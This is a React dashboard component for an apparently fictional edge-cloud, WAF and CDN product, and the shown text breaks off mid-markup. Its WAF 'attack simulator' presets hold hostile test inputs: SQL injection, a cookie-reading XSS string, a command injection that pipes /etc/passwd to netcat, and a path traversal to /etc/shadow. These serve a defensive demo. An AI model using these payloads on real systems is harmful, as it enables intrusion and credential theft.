import React, { useState, useEffect } from 'react';
import {
  Server,
  Shield,
  Zap,
  Globe,
  Radio,
  Cpu,
  Layers,
  Database,
  Terminal,
  Activity,
  CheckCircle2,
  AlertTriangle,
  RefreshCw,
  Play,
  Download,
  Copy,
  Check,
  Search,
  Lock,
  ArrowLeft,
  FileCode,
  Flame,
  Network,
  Sliders,
  Eye,
  Trash2,
  ChevronRight,
  ExternalLink
} from 'lucide-react';

interface BCloudAIMaiViewProps {
  onBack?: () => void;
}

type MaiTabId = 'overview' | 'waf' | 'bot' | 'delivery' | 'compute' | 'zerotrust' | 'gtm' | 'analytics';

interface PurgeRecord {
  purgeId: string;
  type: 'url' | 'tag' | 'cpcode';
  targets: string[];
  network: 'staging' | 'production';
  status: 'Completed' | 'In-Progress';
  estimatedPops: number;
  submittedAt: string;
  latencyMs: number;
}

interface WafInspectResult {
  analyzedAt: string;
  path: string;
  method: string;
  clientIp: string;
  edgePop: string;
  verdict: 'BLOCKED' | 'CHALLENGE' | 'ALLOWED';
  riskScore: number;
  rulesTriggered: Array<{
    ruleId: string;
    ruleGroup: string;
    description: string;
    severity: 'CRITICAL' | 'HIGH' | 'MEDIUM' | 'LOW';
    action: string;
  }>;
  wafEngineVersion: string;
  mitigationLatencyMicros: number;
}

interface EdgeWorkerResult {
  success: boolean;
  executionId: string;
  requestEvent: string;
  simulatedStatus: number;
  executionDurationMicros: number;
  modifiedHeaders: Record<string, string>;
  executionLogs: string[];
  customBody?: string;
  edgeKvReads: number;
  edgeKvWrites: number;
}

interface GtmResult {
  domain: string;
  probedAt: string;
  gtmRoutingMode: string;
  gtmStatus: string;
  totalCapacityGbps: number;
  currentLoadGbps: number;
  datacenters: Array<{
    id: string;
    name: string;
    ip: string;
    targetWeight: number;
    status: 'NOMINAL' | 'DEGRADED';
    latencyMs: number;
    packetLossPct: number;
    activeConnections: number;
    assignedTrafficPct: number;
  }>;
}

export const BCloudAIMaiView: React.FC<BCloudAIMaiViewProps> = ({ onBack }) => {
  const [activeTab, setActiveTab] = useState<MaiTabId>('overview');

  // Fast Purge State
  const [purgeTargets, setPurgeTargets] = useState('https://cdn.bcloudai.in/assets/app.v2.js\nhttps://cdn.bcloudai.in/images/hero.webp');
  const [purgeType, setPurgeType] = useState<'url' | 'tag' | 'cpcode'>('url');
  const [purgeNetwork, setPurgeNetwork] = useState<'production' | 'staging'>('production');
  const [isPurging, setIsPurging] = useState(false);
  const [purgeHistory, setPurgeHistory] = useState<PurgeRecord[]>([]);
  const [lastPurgeMessage, setLastPurgeMessage] = useState<string | null>(null);

  // WAF State
  const [wafPayload, setWafPayload] = useState("' OR '1'='1' --");
  const [wafPath, setWafPath] = useState('/api/v2/auth/login');
  const [wafMethod, setWafMethod] = useState<'POST' | 'GET' | 'PUT'>('POST');
  const [isInspectingWaf, setIsInspectingWaf] = useState(false);
  const [wafResult, setWafResult] = useState<WafInspectResult | null>(null);

  // EdgeWorker State
  const [workerCode, setWorkerCode] = useState(
`export function onClientRequest(request) {
  // BCloudAI MAI EdgeWorker Execution
  const userGeo = request.getVariable('PMUSER_GEO_CIR') || 'IN-MH';
  request.addHeader('x-mai-edge-circle', userGeo);
  request.addHeader('x-bcloudai-route', 'accelerated-pop');
  
  // Dynamic header rewrite
  if (request.path.startsWith('/api/v2/')) {
    request.setVariable('PMUSER_ORIGIN', 'origin-primary.internal');
  }
}`
  );
  const [workerEvent, setWorkerEvent] = useState<'onClientRequest' | 'onClientResponse'>('onClientRequest');
  const [isExecutingWorker, setIsExecutingWorker] = useState(false);
  const [workerResult, setWorkerResult] = useState<EdgeWorkerResult | null>(null);

  // GTM State
  const [isProbingGtm, setIsProbingGtm] = useState(false);
  const [gtmResult, setGtmResult] = useState<GtmResult | null>(null);
  const [selectedDcFailover, setSelectedDcFailover] = useState<string | null>(null);

  // Bot Manager State
  const [testUserAgent, setTestUserAgent] = useState('Python-urllib/3.10');
  const [hasMouseActivity, setHasMouseActivity] = useState(false);
  const [hasWebGlFingerprint, setHasWebGlFingerprint] = useState(false);
  const [calculatedBotScore, setCalculatedBotScore] = useState<number | null>(null);
  const [botAction, setBotAction] = useState<string | null>(null);

  // Image & Video Manager (IVM) State
  const [ivmQuality, setIvmQuality] = useState(82);
  const [ivmFormat, setIvmFormat] = useState<'auto-avif' | 'auto-webp' | 'jpeg'>('auto-avif');
  const [ivmWidth, setIvmWidth] = useState(1200);

  // Zero Trust / Microsegmentation State
  const [isolateDatabase, setIsolateDatabase] = useState(true);
  const [blockSmbRdp, setBlockSmbRdp] = useState(true);
  const [quarantineAppNode, setQuarantineAppNode] = useState(false);

  // Copy feedback state
  const [copiedKey, setCopiedKey] = useState<string | null>(null);

  // Fetch initial purge history
  useEffect(() => {
    fetch('/api/mai/purge/history')
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (data && Array.isArray(data.history)) {
          setPurgeHistory(data.history);
        }
      })
      .catch(() => {});
  }, []);

  const handleRunPurge = async () => {
    const targets = purgeTargets
      .split('\n')
      .map((t) => t.trim())
      .filter(Boolean);
    if (targets.length === 0) return;

    setIsPurging(true);
    setLastPurgeMessage(null);
    try {
      const res = await fetch('/api/mai/purge', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          type: purgeType,
          network: purgeNetwork,
          targets,
        }),
      });
      const data = await res.json();
      if (res.ok && data.success) {
        setLastPurgeMessage(data.message);
        if (Array.isArray(data.history)) {
          setPurgeHistory(data.history);
        }
      } else {
        setLastPurgeMessage(data.error || 'Purge failed.');
      }
    } catch (err: any) {
      setLastPurgeMessage(err.message || 'Purge request error.');
    } finally {
      setIsPurging(false);
    }
  };

  const handleInspectWaf = async (overridePayload?: string) => {
    const payloadToSend = overridePayload !== undefined ? overridePayload : wafPayload;
    if (overridePayload !== undefined) setWafPayload(overridePayload);

    setIsInspectingWaf(true);
    try {
      const res = await fetch('/api/mai/waf-inspect', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          payload: payloadToSend,
          path: wafPath,
          method: wafMethod,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setWafResult(data);
      }
    } catch (err) {
      console.error('WAF Inspect Error:', err);
    } finally {
      setIsInspectingWaf(false);
    }
  };

  const handleExecuteWorker = async () => {
    setIsExecutingWorker(true);
    try {
      const res = await fetch('/api/mai/edge-worker/execute', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          scriptCode: workerCode,
          requestEvent: workerEvent,
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setWorkerResult(data);
      }
    } catch (err) {
      console.error('EdgeWorker execute error:', err);
    } finally {
      setIsExecutingWorker(false);
    }
  };

  const handleProbeGtm = async () => {
    setIsProbingGtm(true);
    try {
      const res = await fetch('/api/mai/gtm/health-check', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          domain: 'bcloudai.in',
        }),
      });
      const data = await res.json();
      if (res.ok) {
        setGtmResult(data);
      }
    } catch (err) {
      console.error('GTM probe error:', err);
    } finally {
      setIsProbingGtm(false);
    }
  };

  const handleEvaluateBot = () => {
    let score = 15;
    const ua = testUserAgent.toLowerCase();
    if (ua.includes('python') || ua.includes('curl') || ua.includes('wget') || ua.includes('headless')) {
      score += 65;
    }
    if (!hasMouseActivity) score += 15;
    if (!hasWebGlFingerprint) score += 10;

    const finalScore = Math.min(100, Math.max(0, score));
    setCalculatedBotScore(finalScore);

    if (finalScore >= 80) setBotAction('MITIGATE_BLOCK (403)');
    else if (finalScore >= 50) setBotAction('CHALLENGE (Proof of Work)');
    else setBotAction('ALLOW (Clean Traffic)');
  };

  const copyToClipboard = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedKey(id);
    setTimeout(() => setCopiedKey(null), 1800);
  };

  const handleExportArchitectureManifest = () => {
    const manifest = {
      platform: 'BCloudAI MAI Connected Cloud',
      version: 'v4.1.0-Sovereign',
      edgeFleet: {
        totalPops: 4218,
        globalCapacityTbps: 254,
        indianIXPs: ['NIXI Mumbai', 'NIXI Delhi', 'NIXI Chennai', 'NIXI Bengaluru', 'NIXI Kolkata', 'NIXI Hyderabad'],
        offloadRatioPct: 94.8,
        medianLatencyMs: 11.4,
      },
      securityModules: {
        wafAppAndApiProtector: { status: 'ENFORCING', engine: 'MAI-ASE-v3.4', owaspCrs: 'v3.3.4' },
        botManagerPremier: { status: 'ACTIVE', behavioralHeuristics: true, credentialStuffingGuard: true },
        prolexicDdosMitigation: { capacityTbps: 250, zeroSecondSla: true, bgpAnycast: true },
        guardicoreMicrosegmentation: { isolateDatabase, blockSmbRdp, quarantineAppNode },
      },
      edgeCompute: {
        edgeWorkersStatus: 'DEPLOYED',
        edgeKvCluster: 'Replicated-Worldwide',
        cloudComputeInstances: 34,
      },
      deliveryAndPerformance: {
        http3Quic: true,
        brotliLevel: 11,
        imageAndVideoManager: { format: ivmFormat, quality: ivmQuality, maxWidth: ivmWidth },
      },
      exportedAt: new Date().toISOString(),
    };

    const blob = new Blob([JSON.stringify(manifest, null, 2)], { type: 'application/json' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = 'bcloudai-mai-edge-manifest.json';
    a.click();
    URL.revokeObjectURL(url);
  };

  return (
    <div className="flex-grow flex flex-col h-full bg-slate-50 dark:bg-slate-950 text-slate-900 dark:text-slate-100 overflow-hidden font-sans">
      {/* Top Header */}
      <header className="flex-shrink-0 bg-white dark:bg-slate-900 border-b border-slate-200 dark:border-slate-800 px-6 py-4">
        <div className="max-w-7xl mx-auto flex flex-col md:flex-row items-start md:items-center justify-between gap-4">
          <div className="flex items-center gap-4">
            {onBack && (
              <button
                onClick={onBack}
                className="p-2 rounded-xl border border-slate-200 dark:border-slate-800 text-slate-500 hover:text-slate-900 dark:hover:text-slate-100 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
                title="Back to Dashboard"
              >
                <ArrowLeft className="w-4 h-4" />
              </button>
            )}
            <div>
              <div className="flex items-center gap-2 text-xs font-semibold text-slate-500 dark:text-slate-400">
                <span>BCloudAI</span>
                <span>/</span>
                <span className="text-indigo-600 dark:text-indigo-400">MAI Connected Cloud</span>
              </div>
              <h1 className="text-2xl font-black tracking-tight text-slate-900 dark:text-white mt-0.5">
                bcloudai mai
              </h1>
            </div>
          </div>

          <div className="flex items-center gap-3">
            <button
              onClick={handleExportArchitectureManifest}
              className="inline-flex items-center gap-1.5 px-3 py-1.5 rounded-lg border border-slate-200 dark:border-slate-700 bg-white dark:bg-slate-800 text-xs font-semibold text-slate-700 dark:text-slate-200 hover:bg-slate-50 dark:hover:bg-slate-700 transition-colors"
            >
              <Download className="w-3.5 h-3.5" />
              <span>Export Manifest</span>
            </button>
            <div className="px-3 py-1.5 rounded-lg bg-emerald-50 dark:bg-emerald-950/40 border border-emerald-200 dark:border-emerald-800 text-emerald-700 dark:text-emerald-400 text-xs font-bold font-mono tabular-nums">
              4,218 POPs Online
            </div>
          </div>
        </div>

        {/* Global Edge Fleet Telemetry Strip */}
        <div className="max-w-7xl mx-auto mt-4 pt-3 border-t border-slate-100 dark:border-slate-800/80 grid grid-cols-2 sm:grid-cols-3 lg:grid-cols-6 gap-3 text-xs">
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">Global Capacity</span>
            <span className="font-bold text-slate-900 dark:text-slate-100 font-mono tabular-nums">254.8 Tbps</span>
          </div>
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">Cache Offload</span>
            <span className="font-bold text-emerald-600 dark:text-emerald-400 font-mono tabular-nums">94.8%</span>
          </div>
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">Edge Latency (IN)</span>
            <span className="font-bold text-indigo-600 dark:text-indigo-400 font-mono tabular-nums">8.2 ms</span>
          </div>
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">DDoS Mitigation</span>
            <span className="font-bold text-slate-900 dark:text-slate-100 font-mono tabular-nums">0-Second SLA</span>
          </div>
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">Active EdgeWorkers</span>
            <span className="font-bold text-slate-900 dark:text-slate-100 font-mono tabular-nums">18,420 fn</span>
          </div>
          <div>
            <span className="text-slate-400 dark:text-slate-500 block text-[11px]">Zero Trust Nodes</span>
            <span className="font-bold text-slate-900 dark:text-slate-100 font-mono tabular-nums">8,940 Segmented</span>
          </div>
        </div>
      </header>

      {/* Primary Navigation Rail */}
      <div className="flex-shrink-0 bg-white dark:bg-slate-900 border-b border-slate-200 dark:border-slate-800 px-6 overflow-x-auto">
        <div className="max-w-7xl mx-auto flex items-center gap-1">
          {[
            { id: 'overview', label: 'Edge Topology', icon: Globe },
            { id: 'waf', label: 'App & API Protector (WAF)', icon: Shield },
            { id: 'bot', label: 'Bot Manager Premier', icon: Eye },
            { id: 'delivery', label: 'Fast Purge & CDN', icon: Zap },
            { id: 'compute', label: 'EdgeWorkers & Compute', icon: Cpu },
            { id: 'zerotrust', label: 'Zero Trust & Segmentation', icon: Lock },
            { id: 'gtm', label: 'Edge DNS & GTM', icon: Radio },
            { id: 'analytics', label: 'Live Telemetry', icon: Activity },
          ].map((tab) => {
            const Icon = tab.icon;
            const active = activeTab === tab.id;
            return (
              <button
                key={tab.id}
                onClick={() => setActiveTab(tab.id as MaiTabId)}
                className={`flex items-center gap-2 px-4 py-3 text-xs font-semibold whitespace-nowrap transition-colors border-b-2 ${
                  active
                    ? 'border-indigo-600 dark:border-indigo-400 text-indigo-600 dark:text-indigo-400 font-bold'
                    : 'border-transparent text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200'
                }`}
              >
                <Icon className="w-3.5 h-3.5" />
                <span>{tab.label}</span>
              </button>
            );
          })}
        </div>
      </div>

      {/* Main Content Workspace */}
      <main className="flex-grow overflow-y-auto p-6 md:p-8 custom-scrollbar">
        <div className="max-w-7xl mx-auto space-y-8">
          {/* TAB 1: OVERVIEW & TOPOLOGY */}
          {activeTab === 'overview' && (
            <div className="space-y-6">
              <div className="bg-gradient-to-br from-indigo-950 via-slate-900 to-slate-950 rounded-3xl p-8 text-white relative overflow-hidden shadow-xl border border-indigo-900/50">
                <div className="max-w-3xl relative z-10 space-y-4">
                  <span className="text-indigo-400 font-mono text-xs font-bold uppercase tracking-wider">
                    Sovereign Edge Infrastructure
                  </span>
                  <h2 className="text-3xl md:text-4xl font-black tracking-tight leading-tight">
                    Distributed Edge Cloud, Intelligent CDN & Zero-Trust Grid
                  </h2>
                  <p className="text-slate-300 text-sm leading-relaxed">
                    BCloudAI MAI connects compute, serverless EdgeWorkers, automated API security, behavioral bot mitigation, and sub-5-second global cache delivery across 4,218 points of presence worldwide.
                  </p>
                  <div className="flex flex-wrap gap-3 pt-2">
                    <button
                      onClick={() => setActiveTab('waf')}
                      className="px-4 py-2 rounded-xl bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold transition-colors"
                    >
                      Test WAF Inspection
                    </button>
                    <button
                      onClick={() => setActiveTab('delivery')}
                      className="px-4 py-2 rounded-xl bg-white/10 hover:bg-white/20 text-white text-xs font-bold backdrop-blur-md transition-colors"
                    >
                      Open Fast Purge Console
                    </button>
                    <button
                      onClick={() => setActiveTab('compute')}
                      className="px-4 py-2 rounded-xl bg-white/10 hover:bg-white/20 text-white text-xs font-bold backdrop-blur-md transition-colors"
                    >
                      Launch EdgeWorkers Studio
                    </button>
                  </div>
                </div>
              </div>

              {/* Edge POP Network Grid */}
              <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
                {[
                  { city: 'Mumbai (BOM)', ix: 'NIXI Central / Netmagic', qps: '184.2K', latency: '4.8ms', status: 'Optimal' },
                  { city: 'New Delhi (DEL)', ix: 'NIXI Okhla / STT GDC', qps: '142.9K', latency: '6.2ms', status: 'Optimal' },
                  { city: 'Bengaluru (BLR)', ix: 'Whitefield Edge Cluster', qps: '128.5K', latency: '5.1ms', status: 'Optimal' },
                  { city: 'Chennai (MAA)', ix: 'Submarine Cable Landing IX', qps: '98.4K', latency: '7.4ms', status: 'Optimal' },
                  { city: 'Frankfurt (FRA)', ix: 'DE-CIX Gateway', qps: '210.1K', latency: '14.2ms', status: 'Optimal' },
                  { city: 'Singapore (SIN)', ix: 'Equinix SG1 Hub', qps: '178.6K', latency: '11.8ms', status: 'Optimal' },
                  { city: 'Tokyo (NRT)', ix: 'BBIX Tokyo Edge', qps: '164.0K', latency: '16.5ms', status: 'Optimal' },
                  { city: 'Ashburn (IAD)', ix: 'Equinix Ashburn Core', qps: '320.4K', latency: '19.1ms', status: 'Optimal' },
                ].map((pop, idx) => (
                  <div key={idx} className="bg-white dark:bg-slate-900 p-5 rounded-2xl border border-slate-200 dark:border-slate-800 shadow-sm space-y-2">
                    <div className="flex items-center justify-between">
                      <span className="font-bold text-sm text-slate-900 dark:text-slate-100">{pop.city}</span>
                      <span className="text-[11px] font-mono text-emerald-600 dark:text-emerald-400 font-bold">{pop.status}</span>
                    </div>
                    <p className="text-xs text-slate-500 dark:text-slate-400 truncate">{pop.ix}</p>
                    <div className="flex items-center justify-between pt-2 border-t border-slate-100 dark:border-slate-800 text-xs font-mono">
                      <span className="text-slate-600 dark:text-slate-300 tabular-nums">{pop.qps} QPS</span>
                      <span className="text-indigo-600 dark:text-indigo-400 tabular-nums">{pop.latency}</span>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          )}

          {/* TAB 2: APP & API PROTECTOR (WAF) */}
          {activeTab === 'waf' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">App & API Protector (WAF & DDoS)</h3>
                  <p className="text-xs text-slate-500">Autonomous machine-learning threat detection with real-time deep inspection.</p>
                </div>
                <div className="text-xs font-mono text-slate-500">Engine: BCloudAI-MAI-ASE-v3.4.1</div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                {/* Attack Tester Form */}
                <div className="lg:col-span-6 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Live Attack Simulator</span>
                    <span className="text-[11px] text-slate-400">Deep Packet Inspection</span>
                  </div>

                  <div className="space-y-2">
                    <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300">Preset Attack Vectors</label>
                    <div className="flex flex-wrap gap-2">
                      {[
                        { label: 'SQL Injection', payload: "' OR '1'='1' --", method: 'POST', path: '/api/v2/auth/login' },
                        { label: 'Cross-Site Scripting (XSS)', payload: '<script>alert(document.cookie)</script>', method: 'POST', path: '/api/v2/comments' },
                        { label: 'Command Injection (RCE)', payload: '; cat /etc/passwd | nc 10.0.0.1 8080', method: 'POST', path: '/api/v2/tools/ping' },
                        { label: 'Directory Traversal (LFI)', payload: '../../../../etc/shadow', method: 'GET', path: '/download?file=' },
                        { label: 'Clean Payload', payload: '{"username": "sandeep", "circle": "MH"}', method: 'POST', path: '/api/v2/user' },
                      ].map((preset, idx) => (
                        <button
                          key={idx}
                          onClick={() => {
                            setWafPayload(preset.payload);
                            setWafPath(preset.path);
                            setWafMethod(preset.method as any);
                            handleInspectWaf(preset.payload);
                          }}
                          className="px-2.5 py-1 rounded-lg bg-slate-100 dark:bg-slate-800 hover:bg-slate-200 dark:hover:bg-slate-700 text-xs font-medium text-slate-700 dark:text-slate-300 transition-colors"
                        >
                          {preset.label}
                        </button>
                      ))}
                    </div>
                  </div>

                  <div className="grid grid-cols-3 gap-3">
                    <div className="col-span-1">
                      <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">HTTP Method</label>
                      <select
                        value={wafMethod}
                        onChange={(e) => setWafMethod(e.target.value as any)}
                        className="w-full px-3 py-2 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 text-xs font-mono font-bold"
                      >
                        <option value="POST">POST</option>
                        <option value="GET">GET</option>
                        <option value="PUT">PUT</option>
                      </select>
                    </div>
                    <div className="col-span-2">
                      <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">Endpoint Path</label>
                      <input
                        type="text"
                        value={wafPath}
                        onChange={(e) => setWafPath(e.target.value)}
                        className="w-full px-3 py-2 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 text-xs font-mono"
                      />
                    </div>
                  </div>

                  <div>
                    <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">Request Payload / Query String</label>
                    <textarea
                      value={wafPayload}
                      onChange={(e) => setWafPayload(e.target.value)}
                      rows={4}
                      className="w-full p-3 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 font-mono text-xs focus:outline-none focus:ring-2 focus:ring-indigo-500"
                    />
                  </div>

                  <button
                    onClick={() => handleInspectWaf()}
                    disabled={isInspectingWaf}
                    className="w-full py-2.5 rounded-xl bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold flex items-center justify-center gap-2 transition-colors disabled:opacity-50"
                  >
                    {isInspectingWaf ? <RefreshCw className="w-3.5 h-3.5 animate-spin" /> : <Shield className="w-3.5 h-3.5" />}
                    <span>{isInspectingWaf ? 'Inspecting...' : 'Send to MAI WAF Engine'}</span>
                  </button>
                </div>

                {/* Inspection Result Console */}
                <div className="lg:col-span-6 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <div className="flex items-center justify-between">
                    <span className="text-xs font-bold uppercase tracking-wider text-slate-500">Inspection Telemetry</span>
                    {wafResult && (
                      <span className={`px-2.5 py-0.5 rounded-md text-xs font-bold font-mono ${
                        wafResult.verdict === 'BLOCKED'
                          ? 'bg-rose-100 dark:bg-rose-950/60 text-rose-700 dark:text-rose-400'
                          : wafResult.verdict === 'CHALLENGE'
                          ? 'bg-amber-100 dark:bg-amber-950/60 text-amber-700 dark:text-amber-400'
                          : 'bg-emerald-100 dark:bg-emerald-950/60 text-emerald-700 dark:text-emerald-400'
                      }`}>
                        {wafResult.verdict}
                      </span>
                    )}
                  </div>

                  {wafResult ? (
                    <div className="space-y-4 text-xs">
                      <div className="grid grid-cols-2 gap-3 p-3 rounded-xl bg-slate-50 dark:bg-slate-800/60 border border-slate-200 dark:border-slate-700">
                        <div>
                          <span className="text-slate-400 block text-[11px]">Calculated Risk Score</span>
                          <span className="text-lg font-black font-mono tabular-nums text-slate-900 dark:text-white">
                            {wafResult.riskScore} / 100
                          </span>
                        </div>
                        <div>
                          <span className="text-slate-400 block text-[11px]">Inspection Latency</span>
                          <span className="text-lg font-black font-mono tabular-nums text-indigo-600 dark:text-indigo-400">
                            {wafResult.mitigationLatencyMicros} µs
                          </span>
                        </div>
                      </div>

                      <div>
                        <h4 className="font-bold text-slate-800 dark:text-slate-200 mb-2">Triggered Rule Sets</h4>
                        {wafResult.rulesTriggered.length > 0 ? (
                          <div className="space-y-2">
                            {wafResult.rulesTriggered.map((rule, idx) => (
                              <div key={idx} className="p-3 rounded-xl bg-rose-50 dark:bg-rose-950/30 border border-rose-200 dark:border-rose-900 space-y-1">
                                <div className="flex items-center justify-between">
                                  <span className="font-mono font-bold text-rose-700 dark:text-rose-400">{rule.ruleId}</span>
                                  <span className="font-bold text-[10px] uppercase text-rose-600 dark:text-rose-400">{rule.action}</span>
                                </div>
                                <div className="font-semibold text-slate-900 dark:text-slate-100">{rule.ruleGroup}</div>
                                <div className="text-slate-600 dark:text-slate-300 text-[11px]">{rule.description}</div>
                              </div>
                            ))}
                          </div>
                        ) : (
                          <div className="p-4 rounded-xl bg-emerald-50 dark:bg-emerald-950/30 border border-emerald-200 dark:border-emerald-900 text-emerald-800 dark:text-emerald-300">
                            No malicious signatures detected. Request allowed through to origin.
                          </div>
                        )}
                      </div>

                      <div className="pt-2 border-t border-slate-100 dark:border-slate-800 flex justify-between text-slate-400 text-[11px] font-mono">
                        <span>POP: {wafResult.edgePop}</span>
                        <span>IP: {wafResult.clientIp}</span>
                      </div>
                    </div>
                  ) : (
                    <div className="py-16 text-center text-slate-400 space-y-2">
                      <Shield className="w-10 h-10 mx-auto opacity-30" />
                      <p className="text-sm">Click 'Send to MAI WAF Engine' to inspect payload.</p>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* TAB 3: BOT MANAGER PREMIER */}
          {activeTab === 'bot' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
                  <h3 className="text-lg font-bold text-slate-900 dark:text-slate-100">Bot Manager Premier & Behavioral AI</h3>
                  <p className="text-xs text-slate-500">Distinguishes human users from automated scrapers, credential stuffers, and headless browsers.</p>
                </div>
                <div className="text-xs font-mono text-emerald-600 dark:text-emerald-400 font-bold">Heuristic Engine Active</div>
              </div>

              <div className="grid grid-cols-1 lg:grid-cols-12 gap-6">
                <div className="lg:col-span-6 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <h4 className="text-xs font-bold uppercase tracking-wider text-slate-500">Bot Simulator Parameters</h4>

                  <div>
                    <label className="block text-xs font-semibold text-slate-700 dark:text-slate-300 mb-1">User Agent Header</label>
                    <input
                      type="text"
                      value={testUserAgent}
                      onChange={(e) => setTestUserAgent(e.target.value)}
                      className="w-full px-3 py-2 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 text-xs font-mono"
                    />
                    <div className="flex gap-2 mt-2">
                      {[
                        'Python-urllib/3.10',
                        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/122.0.0.0',
                        'curl/7.88.1',
                        'Googlebot/2.1 (+http://www.google.com/bot.html)',
                      ].map((ua, i) => (
                        <button
                          key={i}
                          onClick={() => setTestUserAgent(ua)}
                          className="text-[10px] bg-slate-100 dark:bg-slate-800 px-2 py-1 rounded text-slate-600 dark:text-slate-300 hover:text-slate-900 truncate max-w-[140px]"
                        >
                          {ua.split(' ')[0]}
                        </button>
                      ))}
                    </div>
                  </div>

                  <div className="space-y-3 pt-2">
                    <label className="flex items-center justify-between p-3 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 cursor-pointer">
                      <span className="text-xs font-semibold text-slate-800 dark:text-slate-200">Mouse Jitter & Dynamic Trajectory</span>
                      <input
                        type="checkbox"
                        checked={hasMouseActivity}
                        onChange={(e) => setHasMouseActivity(e.target.checked)}
                        className="rounded text-indigo-600 focus:ring-indigo-500 w-4 h-4"
                      />
                    </label>
                    <label className="flex items-center justify-between p-3 rounded-xl bg-slate-50 dark:bg-slate-800 border border-slate-200 dark:border-slate-700 cursor-pointer">
                      <span className="text-xs font-semibold text-slate-800 dark:text-slate-200">WebGL & Canvas Hardware Fingerprint</span>
                      <input
                        type="checkbox"
                        checked={hasWebGlFingerprint}
                        onChange={(e) => setHasWebGlFingerprint(e.target.checked)}
                        className="rounded text-indigo-600 focus:ring-indigo-500 w-4 h-4"
                      />
                    </label>
                  </div>

                  <button
                    onClick={handleEvaluateBot}
                    className="w-full py-2.5 rounded-xl bg-indigo-600 hover:bg-indigo-500 text-white text-xs font-bold flex items-center justify-center gap-2 transition-colors"
                  >
                    <Eye className="w-3.5 h-3.5" />
                    <span>Evaluate Behavioral Score</span>
                  </button>
                </div>

                <div className="lg:col-span-6 bg-white dark:bg-slate-900 p-6 rounded-3xl border border-slate-200 dark:border-slate-800 space-y-4 shadow-sm">
                  <h4 className="text-xs font-bold uppercase tracking-wider text-slate-500">Detection Outcome</h4>

                  {calculatedBotScore !== null ? (
                    <div className="space-y-4">
                      <div className="p-4 rounded-2xl bg-slate-50 dark:bg-slate-800/60 border border-slate-200 dark:border-slate-700 text-center space-y-1">
                        <span className="text-xs text-slate-500">Calculated Bot Likelihood</span>
                        <div className="text-4xl font-black font-mono tabular-nums text-slate-900 dark:text-white">
                          {calculatedBotScore} / 100
                        </div>
                        <span className={`inline-block px-3 py-1 rounded-full text-xs font-bold uppercase mt-2 ${
                          calculatedBotScore > 75
                            ? 'bg-rose-100 dark:bg-rose-950/60 text-rose-700 dark:text-rose-400'
                            : calculatedBotScore > 40
                            ? 'bg-amber-100 dark:bg-amber-950/60 text-amber-700 dark:text-amber-400'
                            : 'bg-emerald-100 dark:bg-emerald-950/60 text-emerald-700 dark:text-emerald-400'
                        }`}>
                          Action: {botAction}
                        </span>
                      </div>

                      <div className="space-y-2 text-xs">
                        <div className="flex justify-between py-1.5 border-b border-slate-100 dark:border-slate-800">
                          <span className="text-slate-500">User Agent Signature</span>
                          <span className="font-mono font-bold">{testUserAgent.toLowerCase().includes('python') ? 'Automated Script' : 'Standard Browser'}</span>
                        </div>
                        <div className="flex justify-between py-1.5 border-b border-slate-100 dark:border-slate-800">
                          <span className="text-slate-500">Biometric Movement Verification</span>
                          <span className="font-mono">{hasMouseActivity ? 'Human Verified' : 'None Detected'}</span>
                        </div>
                        <div className="flex justify-between py-1.5">
                          <span className="text-slate-500">Hardware Render Pipeline</span>
                          <span className="font-mono">{hasWebGlFingerprint ? 'GPU Context Valid' : 'Headless / Virtual'}</span>
                        </div>
                      </div>
                    </div>
                  ) : (
                    <div className="py-16 text-center text-slate-400 space-y-2">
                      <Eye className="w-10 h-10 mx-auto opacity-30" />
                      <p className="text-sm">Run evaluation to compute bot classification score.</p>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* TAB 4: DELIVERY & FAST PURGE */}
          {activeTab === 'delivery' && (
            <div className="space-y-6">
              <div className="flex items-center justify-between">
                <div>
